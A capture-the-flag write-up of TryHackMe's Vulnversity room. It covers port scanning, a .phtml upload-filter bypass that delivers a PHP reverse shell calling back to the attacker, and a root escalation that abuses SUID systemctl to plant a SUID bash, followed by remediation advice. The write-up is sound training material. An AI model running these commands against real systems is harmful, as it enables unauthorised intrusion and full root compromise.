# TryHackMe — Vulnversity

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu 20.04) |
| **Date** | 2026-12-15 |
| **Skills** | Port scanning, web directory enumeration, file upload filter bypass, PHP reverse shell, SUID privilege escalation via `systemctl` |

> Flags are redacted, following TryHackMe's write-up guidelines.

## Summary

A PHP web application running on a **non-standard port (3333)** exposes an upload panel under `/internal/`. The filter blocks `.php` but not `.phtml`, which Apache still runs as PHP, giving a shell as `www-data`. From there, **`/bin/systemctl` has the SUID bit set** — it shouldn't. systemctl runs its service units as root, so writing a malicious unit and starting it executes arbitrary commands as root; I used it to drop a SUID copy of `bash`.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -oN ports.txt <TARGET>
```

Six ports open:

```bash
sudo nmap -p 21,22,139,445,3128,3333 -sV -sC -oN services.txt <TARGET>
```

| Port | Service | Notes |
|---|---|---|
| 21 | vsftpd 3.0.5 | FTP |
| 22 | OpenSSH 8.2p1 (Ubuntu) | No credentials yet |
| 139/445 | Samba smbd 4 | SMB |
| 3128 | Squid http-proxy 4.10 | Proxy |
| 3333 | Apache 2.4.41 (Ubuntu) | Title "Vuln University" — the web app |

The web server is on **3333**, not 80. Easy to miss if you only scan the usual ports — a reminder to always run a full `-p-` sweep first.

FTP, SMB and the Squid proxy were left untouched: the web app on 3333 was the way in and none of the others was needed.

## 2. Web enumeration

```bash
gobuster dir -u http://<TARGET>:3333 -w /usr/share/wordlists/dirb/common.txt -o web.txt
```

```
/css        (301)
/fonts      (301)
/images     (301)
/internal   (301)
/js         (301)
/index.html (200)
```

**`/internal/`** holds a file upload form. Uploaded files land under `/internal/uploads/`, so anything placed there can be requested — and run — by the web server.

## 3. Initial access — upload filter bypass

The payload is the PHP reverse shell that ships with Kali, with my VPN IP and a listening port filled in, renamed to `.phtml`:

```bash
cp /usr/share/webshells/php/php-reverse-shell.php shell.phtml
# edit: $ip = '<MY_VPN_IP>'; $port = 1234;
```

The filter blocklists `.php` by extension only. **`.phtml`** is a valid PHP extension Apache still executes but the blocklist doesn't catch, so it uploads fine. Start the listener **first**, then request the file:

```bash
nc -lvnp 1234
```

```
http://<TARGET>:3333/internal/uploads/shell.phtml
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Upgrade to a proper TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z, then on Kali: stty raw -echo; fg, then: export TERM=xterm
```

## 4. Privilege escalation — SUID systemctl

List the binaries with the SUID bit set (they run with their **owner's** privileges, root here):

```bash
find / -perm -4000 -type f 2>/dev/null
```

Most results are expected (`passwd`, `su`, `sudo`, `mount`, `pkexec`…). One isn't: **`/bin/systemctl`**. systemctl manages services, which run as root — so if you can start a service you control, its commands run as root.

Write a minimal service unit whose `ExecStart` makes a root-owned, SUID copy of bash:

```bash
TF=/tmp/root.service
printf '[Service]\nType=oneshot\nExecStart=/bin/bash -c "cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash"\n[Install]\nWantedBy=multi-user.target\n' > $TF
/bin/systemctl link /tmp/root.service
/bin/systemctl enable --now /tmp/root.service
```

`enable --now` triggers the `ExecStart` immediately as root. That leaves a SUID bash in `/tmp`:

```bash
ls -la /tmp/rootbash   # -rwsr-sr-x ... root root
/tmp/rootbash -p       # id -> euid=0(root)
```

The **`-p`** flag matters: without it bash drops the inherited root privileges on startup. The root flag is in `/root/root.txt`.

## Attack chain

```
nmap -p- → Apache "Vuln University" on :3333 (not :80)
         → gobuster → /internal (upload) → /internal/uploads (storage)
         → .php blocked → .phtml bypass → PHP reverse shell → www-data
         → find SUID → /bin/systemctl → malicious .service → SUID bash → root
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| Upload filter uses an extension blocklist | Allowlist permitted types, verify content, rename uploads, and store them outside the web root or where PHP won't run |
| PHP runs inside `/internal/uploads` | Disable script execution in the upload directory (Apache `php_admin_flag engine off` or a `<FilesMatch>` deny) |
| SUID bit on `/bin/systemctl` | Never set SUID on service managers or interpreters; audit with `find / -perm -4000` |
| Web app reachable with no auth on 3333 | Put an authentication layer in front of internal panels; don't rely on an unusual port for secrecy |

## Lessons learned

- **Scan all ports first.** The whole app lived on 3333; a default top-ports scan would have missed it.
- **Blocklists fail.** `.phtml`, `.php5` and others are valid PHP extensions a `.php` blocklist doesn't catch.
- **Listener first, trigger second.** If nothing is listening when the shell connects back, it just exits.
- **GTFOBins verbatim can mislead.** The systemctl SUID entry uses `./systemctl` (assumes you're in the binary's directory — my binary was in `/bin`, so I needed the full path) and its example writes output to a file, printing nothing to screen. It wasn't "not working"; it was working silently. Read what the payload actually does before assuming it failed.
- **SUID + `-p`.** Worth knowing why `-p` is needed, not just copying it from GTFOBins: it keeps the effective root UID instead of dropping it.
